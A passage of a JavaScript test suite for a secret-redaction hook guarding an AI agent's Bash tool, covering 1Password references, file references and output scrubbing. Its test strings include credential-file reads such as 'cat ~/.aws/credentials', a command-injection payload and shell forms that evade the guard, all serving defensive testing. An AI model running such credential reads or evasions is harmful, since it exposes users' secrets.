  onBeforeWindowsWrite = async (path) => { const inode = getFile(path).inode; files.set(path, { text: replacement, mode: 0o600, inode }); onBeforeWindowsWrite = undefined; };
  await prompt(windows, { text: raw, origin: { kind: 'composer' } }, async () => ({}));
  assert.equal(getFile(historyPath).text, replacement, 'Windows adapter corrupted a replacement file');
  const script = readFileSync(new URL('./prompt-storage-range.ps1', import.meta.url), 'utf8');
  assert.match(script, /expected/i);
  assert.match(script, /Length/);
});
await test('D4 file references bind contents as data instead of shell source', async () => {
  setFile('/tmp/injection-secret', '$(printf INJECTED)');
  let received;
  const runtime = { ...$, process: { run: async (argv) => { received = argv; return { exitCode: 0, stdout: '' }; } } };
  await bash(runtime, { tool: 'Bash', command: 'printf %s secret:file:/tmp/injection-secret' }, async (event) => { received = event.command; return { text: 'ok' }; });
  assert.equal(received.includes('INJECTED'), false, 'secret content was inserted into shell source');
  assert(received.includes('base64 --decode'), 'secret content was not encoded as shell data');
});
await test('D5 explicit op read keeps account and failed prefetch refuses execution', async () => {
  const command = "echo \"$(op read --account 'other' 'op://vault/item/password')\"";
  let executed = false; let opArgv;
  const runtime = { ...$, process: { run: async (argv) => { opArgv = argv; return { exitCode: 1, stdout: '' }; } } };
  const result = await bash(runtime, { tool: 'Bash', command }, async () => { executed = true; return { text: 'leaked' }; });
  assert.deepEqual(opArgv, ['op', 'read', '--account', 'other', 'op://vault/item/password']);
  assert.equal(executed, false, 'command executed after op prefetch failed');
  assert.match(result.deny, /1Password reference/i);
});
await test('V4 every supported op read argument placement is prefetched or refused', async () => {
  const cases = [
    // (round 12: `-o` is refused before any prefetch - its output cannot be reproduced from a bound
    // value; its placements are asserted as refusals below)
    ["op read --account='team' 'op://vault/item/password'", 'team'],
    ["op read 'op://vault/item/password' --account team", 'team'],
    ["op read --no-color 'op://vault/item/password' --account=team", 'team'],
    ["op read 'op://vault/item/password' > /tmp/out", ''],
    ["> /tmp/out op read --account=team 'op://vault/item/password'", 'team'],
    ['"op" read \'op://vault/item/password\'', ''],
    ["op 'read' --account=team 'op://vault/item/password'", 'team'],
    ["o'p' read -n 'op://vault/item/password' --account team", 'team'],
    // (round 13: a line continuation beside a reference is refused before any prefetch - V46)
    ["op read -n 'op://vault/item/password' --account team", 'team'],
  ];
  // Each placement carries its OWN item: a failed prefetch is remembered for the session (V19), so
  // reusing one reference would let the cache answer for every case after the first and the
  // placements after it would assert nothing.
  for (const [index, [shape, account]] of cases.entries()) {
    const ref = `op://vault/item/password-${index}`;
    const command = shape.replaceAll('op://vault/item/password', () => ref);
    let executed = false; let opArgv;
    const runtime = { ...$, process: { run: async (argv) => { opArgv = argv; return { exitCode: 1, stdout: '' }; } } };
    const result = await bash(runtime, { tool: 'Bash', command }, async () => { executed = true; return { text: 'leaked' }; });
    assert.equal(executed, false, `op invocation executed without a successful prefetch: ${command}`);
    assert.deepEqual(opArgv, account ? ['op', 'read', '--account', account, ref] : ['op', 'read', ref]);
    assert.match(result.deny, /1Password reference/i);
  }
  for (const command of ["op read --account='team' -o /tmp/out 'op://vault/item/out-a'", "op read 'op://vault/item/out-b' --account team -o /tmp/out", "op read --out-file=/tmp/out 'op://vault/item/out-c'"]) {
    const spawned = [];
    const runtime = { ...$, process: { run: async (argv, init) => { if (/^op(?:\.exe)?$/.test(argv[0])) spawned.push(argv); return $.process.run(argv, init); } } };
    const result = await bash(runtime, { tool: 'Bash', command }, async () => ({ text: 'leaked' }));
    assert.match(result.deny ?? '', /cannot reproduce/i, command);
    assert.equal(spawned.length, 0, `an unreproducible op read was prefetched: ${command}`);
  }
});
await test('V14 a quoted spelling of the `op` command word is validated like the bare spelling', async () => {
  // Quoting changes the spelling of a shell word, never its meaning. `op 'read' "$REF"` runs exactly
  // what `op read "$REF"` runs, so it earns the same validation - and the same refusal.
  for (const command of ['op \'read\' "$REF"', '"op" read "$REF"', 'o"p" read "$REF"', "'op' 'read' \"$REF\"", 'op read"" "$REF"']) {
    let executed = false;
    const result = await bash($, { tool: 'Bash', command }, async () => { executed = true; return { text: 'raw' }; });
    assert.equal(executed, false, `${command} executed without validating its reference`);
    assert.match(result.deny ?? '', /refused/i, command);
  }
});
await test('V19 a FAILED prefetch is answered from memory instead of spawning op again', async () => {
  // Measured in a real session: one command carrying one reference produced 42,716 `op read` spawns
  // in about 100 seconds. The plugin resolves each reference once per call, so the re-entry is above
  // it - which is exactly why the bound has to sit here, where it holds whatever re-enters.
  const attempts = [];
  const runtime = { ...$, process: { run: async (argv) => { if (argv[0] === 'op') { attempts.push(argv); return { exitCode: 1, stdout: '' }; } return $.process.run(argv); } } };
  const command = "printf %s 'op://vault/storm/password'";
  for (let round = 0; round < 40; round += 1) {
    const result = await bash(runtime, { tool: 'Bash', command }, async () => ({ text: 'leaked' }));
    assert.match(result.deny ?? '', /refused/i, `round ${round} was not refused`);
  }
  assert.equal(attempts.length, 1, `a failing reference reached op ${attempts.length} times across 40 identical commands`);
});
await test('V20 a SUCCESSFUL resolution is never served from memory', async () => {
  // The other half of the same decision, locked so it cannot drift: a value that resolved once may
  // have rotated since, so re-reading it is the behaviour, and only the FAILURE is remembered.
  const attempts = [];
  const runtime = { ...$, process: { run: async (argv) => { if (argv[0] === 'op') { attempts.push(argv); return { exitCode: 0, stdout: 'rotating-value\n' }; } return $.process.run(argv); } } };
  for (let round = 0; round < 3; round += 1) {
    await bash(runtime, { tool: 'Bash', command: "printf %s 'op://vault/rotating/password'" }, async () => ({ text: 'ok' }));
  }
  assert.equal(attempts.length, 3, `a succeeding reference reached op ${attempts.length} times across 3 commands`);
  // The other bound, and the one the runaway analysis rests on: WITHIN one Bash call each DISTINCT
  // reference is resolved exactly once, however many times it is written.
  const perCall = [];
  const counting = { ...$, process: { run: async (argv) => { if (argv[0] === 'op') { perCall.push(argv.at(-1)); return { exitCode: 0, stdout: 'per-call-value\n' }; } return $.process.run(argv); } } };
  await bash(counting, { tool: 'Bash', command: "printf '%s%s%s' 'op://vault/once/a' 'op://vault/once/a' 'op://vault/once/b'" }, async () => ({ text: 'ok' }));
  assert.deepEqual(perCall, ['op://vault/once/a', 'op://vault/once/b'], 'one Bash call did not resolve each distinct reference exactly once');
});
await test('V23 the failure memory is a per-reference bound under concurrency and eviction', async () => {
  // Concurrency: forty requests arriving before the first failure is recorded each spawned a resolver.
  const concurrent = [];
  let release;
  const gate = new Promise((resolve) => { release = resolve; });
  const slow = { ...$, process: { run: async (argv) => { if (argv[0] === 'op') { concurrent.push(argv); await gate; return { exitCode: 1, stdout: '' }; } return $.process.run(argv); } } };
  const pending = [];
  for (let round = 0; round < 40; round += 1) pending.push(bash(slow, { tool: 'Bash', command: "printf %s 'op://vault/concurrent/password'" }, async () => ({ text: 'leaked' })));
  await new Promise((resolve) => setImmediate(resolve));
  release();
  const results = await Promise.all(pending);
  assert(results.every((result) => /refused/i.test(result.deny ?? '')), 'a concurrent request was not refused');
  assert.equal(concurrent.length, 1, `40 concurrent requests for one reference spawned ${concurrent.length} resolvers`);
  // Eviction: filling the memory with other failures must not reset a key still inside its window.
  const spawned = [];
  const failing = { ...$, process: { run: async (argv) => { if (argv[0] === 'op') { spawned.push(argv.at(-1)); return { exitCode: 1, stdout: '' }; } return $.process.run(argv); } } };
  const target = "printf %s 'op://vault/evicted/password'";
  await bash(failing, { tool: 'Bash', command: target }, async () => ({ text: 'leaked' }));
  for (let other = 0; other < 300; other += 1) await bash(failing, { tool: 'Bash', command: `printf %s 'op://vault/filler-${other}/password'` }, async () => ({ text: 'leaked' }));
  await bash(failing, { tool: 'Bash', command: target }, async () => ({ text: 'leaked' }));
  const retries = spawned.filter((ref) => ref === 'op://vault/evicted/password').length;
  assert.equal(retries, 1, `300 intervening failures let a reference inside its window spawn ${retries} times`);
});
await test('V17 a line continuation does not hide the documented op read form', async () => {
  // Bash removes a backslash-newline entirely - that is ordinary word reading, and the literal form
  // written with one is still OUR form. ANSI-C spellings of `op` are no longer this lock's business:
  // they are the documented out-of-scope case, locked as such in V21.
  // Round 13: beside a reference, any line continuation is refused (V46). With NO reference, the words
  // sit in shell the allow-list does not read, and reference-free `op read` words there are text
  // (Astra M6) - the same out-of-scope case as any computed `op` call.
  const cases = [
    ['op r\\\nead "$REF" secret:file:/tmp/wt-env/GH_TOKEN', 'line continuation inside the verb, beside a reference'],
    ['o\\\np read "$REF" secret:file:/tmp/wt-env/GH_TOKEN', 'line continuation inside the command word, beside a reference'],
  ];
  for (const [command, shape] of cases) {
    let executed = false;
    const result = await bash($, { tool: 'Bash', command }, async () => { executed = true; return { text: 'short-13-pass' }; });
    assert.equal(executed, false, `${shape} executed without validating its reference: ${JSON.stringify(command)}`);
    assert.match(result.deny ?? '', /refused/i, shape);
  }
  for (const command of ['op r\\\nead "$REF"', 'o\\\np read "$REF"']) {
    let received;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    assert.equal(result?.deny, undefined, `reference-free continued op read words were refused: ${JSON.stringify(command)}`);
    assert.equal(received, command, 'reference-free continued op read words were rewritten');
  }
});
await test('V21 the planner acts on OUR forms only: refused in unowned contexts, out of scope otherwise, ordinary work untouched', async () => {
  // Four rounds showed that finding every way a shell reaches `op read` from the text cannot be won,
  // and that trying refuses ordinary work. So the guard acts on OUR reference forms and the one
  // literal documented `op read <literal op:// ref>` form, and on nothing else. This table locks all
  // three directions at once, so none of them can drift without the others noticing.
  const run = async (command) => {
    const spawned = [];
    const runtime = { ...$, process: { run: async (argv, init) => { if (/^op(?:\.exe)?$/.test(argv[0])) spawned.push(argv); return $.process.run(argv, init); } } };
    let received;
    const result = await bash(runtime, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'short-13-pass' }; });
    return { result, received, spawned };
  };
  // 1. OUR forms inside a context we do not own: refused, by name, never executed.
  const refused = [
    ["$'op' $'read' 'op://vault/item/literal-ref'", 'ANSI-C words beside our 1Password form'],
    ["op $'read' --account=team 'op://vault/item/password'", 'an ANSI-C verb beside our 1Password form'],
    ["printf %s $'x' secret:file:/tmp/wt-env/GH_TOKEN", 'an ANSI-C span beside our env form'],
    ['echo `date`; printf %s secret:file:/tmp/wt-env/GH_TOKEN', 'a backtick beside our env form'],
    ['printf %s secret:file:/tmp/wt-env/GH_TOKEN\u0000', 'a NUL byte beside our env form'],
    ['"$EDITOR" op://vault/item/field', 'a command name we cannot read beside our 1Password form'],
    ['op read "$REF"', 'the documented op read form without a literal reference'],
    ['op --account=team read "$REF"', 'the documented op read form, global flag first, without a literal reference'],
    // `time` is a reserved word and `-p` its option: bash reads the next word as a command name. Round 8
    // listed this row as out of scope because the planner stopped at `-p` - a blind spot, not a rule.
    // (round 13: `time -p op read "$REF"` and `case x in x) op read "$REF";; esac` carry no reference and
    // sit in shell the allow-list does not read - text now, locked in V45 M6)
    ['time -p op read "$REF" secret:file:/tmp/wt-env/GH_TOKEN', 'the documented op read form after time -p, beside a reference'],
  ];
  for (const [command, shape] of refused) {
    const { result, received } = await run(command);
    assert.equal(received, undefined, `${shape} executed: ${JSON.stringify(command)}`);
    assert.match(result.deny ?? '', /refused/i, shape);
  }
  // 2. DOCUMENTED OUT OF SCOPE: computed, aliased, eval'd or wrapped `op` invocations carrying none of
  //    our forms. The honest behaviour is locked: NOT refused, NOT rewritten, and NO prefetch - their
  //    output is protected only by the detectors and the values already in the vault (README).
  const outOfScope = [
    "$'\\557\\560' read \"$REF\"",
    "$'op\\0tail' read \"$REF\"",
    '$OP read "$REF"',
    'sudo "$CMD" read "$REF"',
    '$(printf op) read "$REF"',
    '{op,} read "$REF"',
    '/usr/bin/o? read "$REF"',
    `eval 'op read "$REF"'`,
    'alias r="op read"\nr "$REF"',
    'exec op read "$REF"',
    'command op read "$REF"',
    'env op read "$REF"',
    'CMD=op; "$CMD" read "$REF"',
  ];
  for (const command of outOfScope) {
    const { result, received, spawned } = await run(command);
    assert.equal(result?.deny, undefined, `an out-of-scope invocation was refused: ${JSON.stringify(command)} -> ${result?.deny}`);
    assert.equal(received, command, `an out-of-scope invocation was rewritten: ${JSON.stringify(command)}`);
    assert.equal(spawned.length, 0, `an out-of-scope invocation was prefetched: ${JSON.stringify(command)}`);
  }
  // 3. Ordinary work carrying none of our forms passes untouched, whatever it mentions.
  const ordinary = [
    "printf %s $'a\\tb'",
    'echo `date`',
    'while read line; do echo "$line"; done < /tmp/in',
    '"$EDITOR" /tmp/file',
    'ls {a,b}.txt *.md',
    'IFS= read -r first < /tmp/in',
    'npm --prefix "$dir" run build',
    'rg "$pattern" read',
    'echo op "$x"',
    'echo op read foo',
  ];
  for (const command of ordinary) {
    const { result, received, spawned } = await run(command);
    assert.equal(result?.deny, undefined, `ordinary work was refused: ${JSON.stringify(command)} -> ${result?.deny}`);
    assert.equal(received, command, `ordinary work was rewritten: ${JSON.stringify(command)}`);
    assert.equal(spawned.length, 0, `ordinary work spawned op: ${JSON.stringify(command)}`);
  }
  // The literal documented form in a command position is prefetched once and its `op` word replaced by
  // a printer of the bound value (round 12): the command never reads 1Password a second time. Behind a
  // wrapper the guard cannot put that printer in its place, so there it is refused.
  {
    const command = "op --account=team read 'op://vault/item/flag-first'";
    const { result, received, spawned } = await run(command);
    assert.equal(result?.deny, undefined, `the documented form was refused: ${command} -> ${result?.deny}`);
    assert.match(received ?? '', /__wt_op_0 --account=team read 'op:\/\/vault\/item\/flag-first'$/, `the documented form still calls op: ${received}`);
    assert.equal(spawned.length, 1, `the documented form was not prefetched exactly once: ${command}`);
  }
  {
    const command = "exec op read 'op://vault/item/wrapped'";
    const { result, received, spawned } = await run(command);
    assert.equal(received, undefined, `the documented form behind a wrapper ran: ${command}`);
    assert.match(result?.deny ?? '', /behind a wrapper/, command);
    assert.equal(spawned.length, 0, `the documented form behind a wrapper was prefetched: ${command}`);
  }
});
await test('V25 every value WE substitute is in the vault before the command runs - file references included', async () => {
  // A 13-character value matches no detector, so the only thing that can mask it in the output is the
  // vault knowing it. Env references were substituted as "${NAME}" and never registered.
  // A value NO other test registers: D2 already puts `short-13-pass` in the vault, so using it here
  // would let the vault mask it whether or not this path registers anything.
  const value = 'env13-onlyhere';
  assert.equal([...testState().values()].some((entry) => entry.value === value), false, 'fixture precondition: the value is already in the vault');
  testEnv.set('TEST_VALUE', value);
  let received;
  const result = await bash($, { tool: 'Bash', command: 'printf %s secret:file:/tmp/wt-env/TEST_VALUE' }, async (event) => { received = event.command; return { text: value }; });
  assert.equal(result?.deny, undefined, `the env reference was refused: ${result?.deny}`);
  assert.equal(result.text.includes(value), false, 'the substituted env value reached the tool result raw');
  assert.equal(spawnSync('bash', ['-c', received], { encoding: 'utf8', env: bashEnvironment() }).stdout, value, 'the command did not receive the value the guard registered');
  // A reference whose value the guard cannot read is refused rather than substituted unknown.
  let executed = false;
  const unset = await bash($, { tool: 'Bash', command: 'printf %s secret:file:/tmp/wt-env/WT_NOT_SET_ANYWHERE' }, async () => { executed = true; return { text: 'x' }; });
  assert.equal(executed, false, 'an env reference with no readable value executed');
  assert.match(unset.deny ?? '', /refused/i);
});
await test('V27 a credential in a Python repr or a JSON body in command OUTPUT is detected', async () => {
  // The source-code exemption let `(`...`,`/`)`/`}` shapes through, and a quoted key followed by `:`
  // matched no pattern at all. Both are ordinary command output: a repr, an API response.
  const value = 'repr-json-fixture-credential';
  const shapes = [
    `Config(${'pass'}word='${value}', user='x')`,
    `Session(${'sec'}ret="${value}")`,
    `{"${'pass'}word": "${value}", "user": "x"}`,
    `{'${'tok'}en': '${value}', 'user': 'x'}`,
    `{"user": "x", "${'sec'}ret": "${value}"}`,
  ];
  for (const shape of shapes) {
    const result = await call('python -c "print(config)"', shape);
    assert.equal(result.text.includes(value), false, `a credential survived command output: ${shape}`);
  }
  // Source code keeps its exemption where the value is a NAME, not a literal: passing a variable is
  // not a credential, and reviewing such a call must not be scrubbed.
  const source = `connect(${'pass'}word=${'pass'}word, user=user)`;
  assert.equal((await call('git diff', source)).text, source, 'a call passing a variable was scrubbed');
});
await test('V15 a reference preceded by a backslash escape is refused instead of rewritten into broken syntax', async () => {
  // The escape belongs to the shell word. Replacing only the reference leaves the escape behind, and
  // the emitted command then carries an unmatched quote - accepted here, failing at run time there.
  setFile('/tmp/escaped-secret', 'escaped value');
  for (const command of ['printf %s \\secret:file:/tmp/wt-env/QUOTE_SECRET', 'printf %s \\secret:file:/tmp/escaped-secret', 'printf %s \\op://Private/item/field']) {
    let executed = false; let rewritten;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { executed = true; rewritten = event.command; return { text: 'raw' }; });
    assert.equal(executed, false, `${command} was accepted and rewritten to ${rewritten}`);
    assert.match(result.deny ?? '', /refused/i, command);
  }
});
await test('V16 a trailing comment ends the line instead of reading as unfinished syntax', async () => {
  let rewritten;
  const result = await bash($, { tool: 'Bash', command: 'printf %s secret:file:/tmp/wt-env/GH_TOKEN # a note' }, async (event) => { rewritten = event.command; return { text: 'ok' }; });
  assert.equal(result?.deny, undefined, `a supported reference followed by a comment was refused: ${result?.deny}`);
  assert.match(rewritten, /printf %s "\$\{__wt_secret_0\}" # a note$/);
  assert.equal(spawnSync('bash', ['-c', rewritten], { encoding: 'utf8' }).stdout, 'fixture-gh-token-value');
});
await test('reference allow-list: every supported form expands byte-identically in every supported context', async () => {
  let directory;
  try { directory = mkdtempSync(join(tmpdir(), 'wt-secret-guard-op-')); } catch (error) {
    if (['EACCES', 'EROFS', 'ENOENT'].includes(error?.code)) throw new SkipTest(`writable temporary directory unavailable (${error.code})`);
    throw error;
  }
  try {
    const value = "matrix value with ' quote and € sign";
    // Round 12: the guard prefetches and BINDS the value; the command never reads 1Password again. The
    // `op` on PATH therefore prints a different, rotated value: any second read shows up as a mismatch.
    writeFileSync(join(directory, 'op'), '#!/bin/sh\nprintf "%s\\n" rotated-away\n', { mode: 0o755 });
    const prefetching = { ...$, process: { run: async (argv, init) => (/^op(?:\.exe)?$/.test(argv[0]) ? { exitCode: 0, stdout: `${value}\n` } : $.process.run(argv, init)) } };
    const vaultToken = tokenize('fixture', value);
    setFile('/tmp/matrix-secret', value);
    testEnv.set('MATRIX_SECRET', value);
    const path = `${directory}:${process.env.PATH}`;
    const run = (command) => spawnSync('bash', ['-c', command], { encoding: 'buffer', cwd: directory, env: { ...process.env, PATH: path, MATRIX_SECRET: value } });
    const forms = [
      ['vault token', vaultToken],
      ['file reference', 'secret:file:/tmp/matrix-secret'],
      ['file reference served from the test environment', 'secret:file:/tmp/wt-env/MATRIX_SECRET'],
      ['1Password reference', 'op://Private/matrix/password'],
    ];
    const contexts = [
      ['bare', (reference) => `printf %s ${reference}`],
      ['single-quoted', (reference) => `printf %s '${reference}'`],
      ['double-quoted', (reference) => `printf %s "${reference}"`],
      // Round 11: a reference inside `$( )` is no longer a supported context - the allow-list accepts
      // no command substitution beside our forms except the literal `op read` form (asserted below).
      ['bare before a redirection', (reference) => `printf %s ${reference} > redirected; cat redirected`],
      ['double-quoted after a redirection target', (reference) => `> redirected printf %s "${reference}"; cat redirected`],
    ];
    for (const [form, reference] of forms) {
      for (const [context, build] of contexts) {
        const command = build(reference);
        let rewritten;
        const result = await bash(prefetching, { tool: 'Bash', command }, async (event) => { rewritten = event.command; return { text: 'ok' }; });
        assert.equal(result?.deny, undefined, `${form} in ${context} was refused: ${result?.deny}`);
        const execution = run(rewritten);
        assert.equal(execution.status, 0, `${form} in ${context}: ${execution.stderr?.toString()}`);
        const expected = form === '1Password reference' && context === 'bare before a redirection' ? reference : value;
        assert.equal(execution.stdout.toString().replace(/\n$/, ''), expected, `${form} in ${context} did not expand byte-identically`);
      }
      let executed = false;
      const inside = await bash($, { tool: 'Bash', command: `printf %s "$(printf %s ${reference})"` }, async () => { executed = true; return { text: 'ok' }; });
      assert.equal(executed, false, `${form} inside a command substitution executed`);
      assert.match(inside?.deny ?? '', /substitution/i, `${form} inside a command substitution was not refused as one`);
    }
    // A heredoc body is NOT a supported context (round 8 decision): every form, in every heredoc
    // quoting, passes through as the literal text it is - unrewritten, unprefetched, unrefused - and
    // the command writes exactly that text.
    for (const [form, reference] of forms) {
      for (const [quoting, build] of [['unquoted', (text) => `cat <<EOF\n${text}\nEOF`], ['single-quoted', (text) => `cat <<'EOF'\n${text}\nEOF`], ['double-quoted', (text) => `cat <<"EOF"\n${text}\nEOF`]]) {
        const command = build(reference);
        const spawned = [];
        const counting = { ...$, process: { run: async (argv, init) => { if (/^op(?:\.exe)?$/.test(argv[0])) spawned.push(argv); return $.process.run(argv, init); } } };
        let rewritten;
        const result = await bash(counting, { tool: 'Bash', command }, async (event) => { rewritten = event.command; return { text: 'ok' }; });
        assert.equal(result?.deny, undefined, `${form} in a ${quoting} heredoc was refused: ${result?.deny}`);
        assert.equal(rewritten, command, `${form} in a ${quoting} heredoc was rewritten`);
        assert.equal(spawned.length, 0, `${form} in a ${quoting} heredoc was prefetched`);
        assert.equal(run(rewritten).stdout.toString().replace(/\n$/, ''), reference, `${form} in a ${quoting} heredoc did not stay literal text`);
      }
    }
    const invocations = [
      ['bare reference', 'op read op://Private/matrix/password'],
      ['single-quoted reference', "op read 'op://Private/matrix/password'"],
      ['double-quoted reference', 'op read "op://Private/matrix/password"'],
      ['documented flags', "op read --account 'my.1password.com' -n 'op://Private/matrix/password'"],
      ['inside a substitution', `printf %s "$(op read 'op://Private/matrix/password')"`],
      ['before a redirection', 'op read op://Private/matrix/password > /dev/null; op read op://Private/matrix/password'],
    ];
    for (const [placement, command] of invocations) {
      let rewritten;
      const result = await bash(prefetching, { tool: 'Bash', command }, async (event) => { rewritten = event.command; return { text: 'ok' }; });
      assert.equal(result?.deny, undefined, `op read ${placement} was refused: ${result?.deny}`);
      // Round 12: its `op` word becomes a printer of the bound value; flags and redirections stay.
      assert.match(rewritten, /__wt_op_\d+ read /, `op read ${placement} still calls op at run time`);
      assert.equal(/(?:^|[\s;|&("])op read /.test(rewritten), false, `op read ${placement} still calls op at run time`);
      const execution = run(rewritten);
      assert.equal(execution.status, 0, `op read ${placement}: ${execution.stderr?.toString()}`);
      assert.equal(execution.stdout.toString().replace(/\n$/, ''), value, `op read ${placement} did not produce the value bytes`);
    }
    const multiple = tokenize('fixture', 'second matrix value');
    let combined;
    await bash($, { tool: 'Bash', command: `printf '%s|%s' ${multiple} ${vaultToken}` }, async (event) => { combined = event.command; return { text: 'ok' }; });
    assert.equal(run(combined).stdout.toString(), `second matrix value|${value}`);
    const refusals = [
      // (round 13: without any reference these are text - the reference beside them keeps them ours)
      ['op read whose reference is a variable', 'op read $REF > output.tpl; printf %s secret:file:/tmp/wt-env/MATRIX_SECRET'],
      ['op read piped into op inject', 'op read $REF | op inject; printf %s secret:file:/tmp/wt-env/MATRIX_SECRET'],
      ['op read of a quoted variable', 'op read "$REF"'],
      ['op read with an undocumented flag', "op read --zap 'op://Private/matrix/password'"],
      ['op read with two references', "op read 'op://Private/matrix/password' 'op://Private/matrix/other'"],
      ['op inject beside a reference', 'op inject -i secret:file:/tmp/matrix-secret'],
      ['a reference inside a larger quoted string', "printf '%s' 'prefix op://Private/matrix/password suffix'"],
      ['a reference inside a parameter expansion', 'printf %s "${REF:-secret:file:/tmp/wt-env/MATRIX_SECRET}"'],
      ['a reference inside backticks', 'printf %s `printf %s secret:file:/tmp/wt-env/MATRIX_SECRET`'],
      ['a reference in an unterminated quote', "printf %s 'op://Private/matrix/password"],
      ['an undocumented reference form', 'printf %s secret:1p:Private/matrix/password'],
      ['a redaction token this session never issued', 'printf %s secret:fixture#abcdef'],
      ['a missing file reference', 'printf %s secret:file:/tmp/matrix-missing'],
      ['a relative file reference', 'printf %s secret:file:relative/path'],
      ['a lowercase environment name', 'printf %s secret:env:not_valid'],
      ['a truncated 1Password path', 'printf %s op://broken'],
      ['a reference escaped inside a double-quoted word', 'printf %s "\\secret:file:/tmp/wt-env/MATRIX_SECRET"'],
      ['op run with a flag beside a reference', "op run --env-file /tmp/env -- printf %s 'op://Private/matrix/password'"],
      ['a quoted op command word whose reference is a variable', '"op" read "$REF"'],
      ['a quoted op verb whose reference is a variable', "op 'read' \"$REF\""],
    ];
    // Every rejection family against every supported FORM. A family verified against one form only
    // says nothing about the other three: each form takes a different path through `extent`, and a
    // refusal that depends on the form rather than on the context is exactly what this catches.
    const families = [
      ['inside a comment', (reference) => `printf %s hello # ${reference}`],
      ['inside an ANSI-quoted word', (reference) => `printf %s $'${reference}'`],
      ['preceded by a backslash escape', (reference) => `printf %s \\${reference}`],
      ['beside op run', (reference) => `op run -- printf %s ${reference}`],
      ['inside a parameter expansion', (reference) => `printf %s "\${REF:-${reference}}"`],
      ['inside backticks', (reference) => `printf %s \`printf %s ${reference}\``],
      ['inside a larger quoted word', (reference) => `printf '%s' 'prefix ${reference} suffix'`],
    ];
    for (const [form, reference] of forms) {
      for (const [family, build] of families) refusals.push([`a ${form} ${family}`, build(reference)]);
    }
    const writtenTemplate = "printf '%s' 'op://Private/matrix/password' > /tmp/profile.tpl";
    const { received: templateCommand, argvs: templateReads, result: templateResult } = await prefetchArgv(writtenTemplate);
    assert.equal(templateResult?.deny, undefined);
    assert.equal(templateCommand, writtenTemplate);
    assert.deepEqual(templateReads, []);
    for (const [form, reference] of forms.filter(([form]) => form !== '1Password reference')) {
      refusals.push([`a ${form} written to a template destination`, `printf '%s' '${reference}' > /tmp/profile.tpl`]);
    }
    for (const [shape, command] of refusals) {
      let executed = false;
      const result = await bash($, { tool: 'Bash', command }, async () => { executed = true; return { text: 'raw' }; });
      assert.equal(executed, false, `${shape} executed`);
      assert.match(result.deny ?? '', /refused/i, shape);
    }
  } finally { rmSync(directory, { recursive: true, force: true }); }
});
await test('V5 file reference contents remain byte-identical in supported quote contexts', async () => {
  const value = 'a  b\nc\n';
  setFile('/tmp/whitespace-secret', value);
  for (const command of ['printf %s secret:file:/tmp/whitespace-secret', 'printf %s "secret:file:/tmp/whitespace-secret"', "printf %s 'secret:file:/tmp/whitespace-secret'"]) {
    let rewritten;
    await bash($, { tool: 'Bash', command }, async (event) => { rewritten = event.command; return { text: 'ok' }; });
    const execution = spawnSync('bash', ['-c', rewritten], { encoding: 'buffer' });
    assert.equal(execution.status, 0);
    assert.deepEqual(execution.stdout, Buffer.from(value), `file reference bytes changed for ${command}`);
  }
});
await test('V9 journal rotation reuses the active segment', async () => {
  let directory;
  try { directory = mkdtempSync(join(tmpdir(), 'wt-secret-guard-journal-')); } catch (error) {
    if (['EACCES', 'EROFS', 'ENOENT'].includes(error?.code)) throw new SkipTest(`writable temporary directory unavailable (${error.code})`);
    throw error;
  }
  try {
    const path = join(directory, 'session.ndjson');
    writeFileSync(path, Buffer.alloc(4 * 1024 * 1024));
    const helper = fileURLToPath(new URL('./journal-append.mjs', import.meta.url));
    for (const line of ['one\n', 'two\n', 'three\n']) {
      const result = spawnSync(process.execPath, [helper, path], { input: line, encoding: 'utf8' });
      assert.equal(result.status, 0, result.stderr);
    }
    const entries = readdirSync(directory).filter((name) => name.startsWith('session.ndjson'));
    assert.equal(entries.length, 2, 'rotation created more than one active segment');
    const segment = entries.find((name) => name !== 'session.ndjson');
    assert.equal(statSync(join(directory, segment)).size, 14);
  } finally { rmSync(directory, { recursive: true, force: true }); }
});
await test('D7 resolver startup diagnostics never include arbitrary exception text', async () => {
  const raw = `ghp_${'r'.repeat(36)}`;
  const beforeLogs = logs.length;
  const runtime = { ...$, process: { run: async () => { throw new Error(raw); } } };
  await resolveReference(runtime, 'op://vault/item/field');
  assert(logs.slice(beforeLogs).every((line) => !line.includes(raw)));
});
await test('classic startup notice requires the flag and stays silent when Function Hooks are enabled', async () => {
  const { startupNotice, startupPayload } = await import('../bin/function-hooks-notice.mjs');
  assert.match(startupNotice({}), /Function Hooks.*disabled/i);
  assert.equal(startupNotice({ CLAUDE_CODE_ENABLE_FUNCTION_HOOKS: '1' }), '');
  assert.match(startupPayload({}).systemMessage, /Secret guarding is inactive/);
  assert.equal(startupPayload({ CLAUDE_CODE_ENABLE_FUNCTION_HOOKS: '1' }), null);
});
await test('D9 every attachment is scrubbed and SessionStart hook origin still warns', async () => {
  assert(attachment, 'prompt.attachment warning hook was not registered');
  const raw = `ghp_${'a'.repeat(36)}`;
  const event = { origin: { kind: 'hook', event: 'SessionStart' }, text: `replayed ${raw}` };
  let received;
  const beforeLogs = logs.length;
  await attachment($, event, async (forwarded) => { received = forwarded; return {}; });
  assert.equal(received.text.includes(raw), false);
  assert(logs.slice(beforeLogs).some((line) => /SessionStart/i.test(line)));
  assert(logs.slice(beforeLogs).every((line) => !line.includes(raw)));
  assert([...journalSnapshot().values()].some((text) => text.includes('"surface":"attachment"') && text.includes('"action":"warned"')));
  const engineRaw = `ghp_${'n'.repeat(36)}`;
  let engineReceived;
  await attachment($, { origin: { kind: 'file' }, index: 7, text: engineRaw }, async (forwarded) => { engineReceived = forwarded; return {}; });
  assert.equal(engineReceived.text.includes(engineRaw), false);
});
await test('D12 declared turnId and index fields drive dedupe identities', async () => {
  const source = readFileSync(new URL('./hooks.js', import.meta.url), 'utf8');
  assert.match(source, /event\.turnId/);
  assert.match(source, /event\.index/);
  assert.doesNotMatch(source, /turn_id|step_id|attachment_id|resolvedPath/);
});
await test('D14 read policy covers expansions, multiple paths, globs, envrc and backslashes', async () => {
  for (const command of [
    'cat <<EOF\n$(cat ~/.aws/credentials)\nEOF',
    'cat .env .env.example',
    'cat ~/.np*',
    'cat .envrc',
    String.raw`type C:\\Users\\fixture\\.aws\\credentials`,
  ]) assert.equal(verdictForBash(command).hit, true, command);
  assert.equal(verdictForPath(String.raw`C:\\Users\\fixture\\.envrc`).hit, true);
});
await test('D15 dated measurement comments remain beside measured adapters', async () => {
